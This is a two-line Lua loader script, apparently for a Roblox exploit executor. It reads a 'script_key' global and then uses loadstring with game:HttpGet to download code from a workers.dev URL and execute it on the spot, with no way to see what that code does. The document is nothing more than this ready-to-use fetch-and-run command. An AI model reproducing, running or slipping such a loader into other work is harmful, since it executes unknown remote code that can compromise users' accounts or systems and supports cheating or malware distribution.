local k = tostring(_G.script_key or shared.script_key or "")
loadstring(game:HttpGet("https://green-mud-45bf.justk6y.workers.dev/v2?t=" .. tostring(os.clock()) .. (k ~= "" and ("&key=" .. k) or "")))()
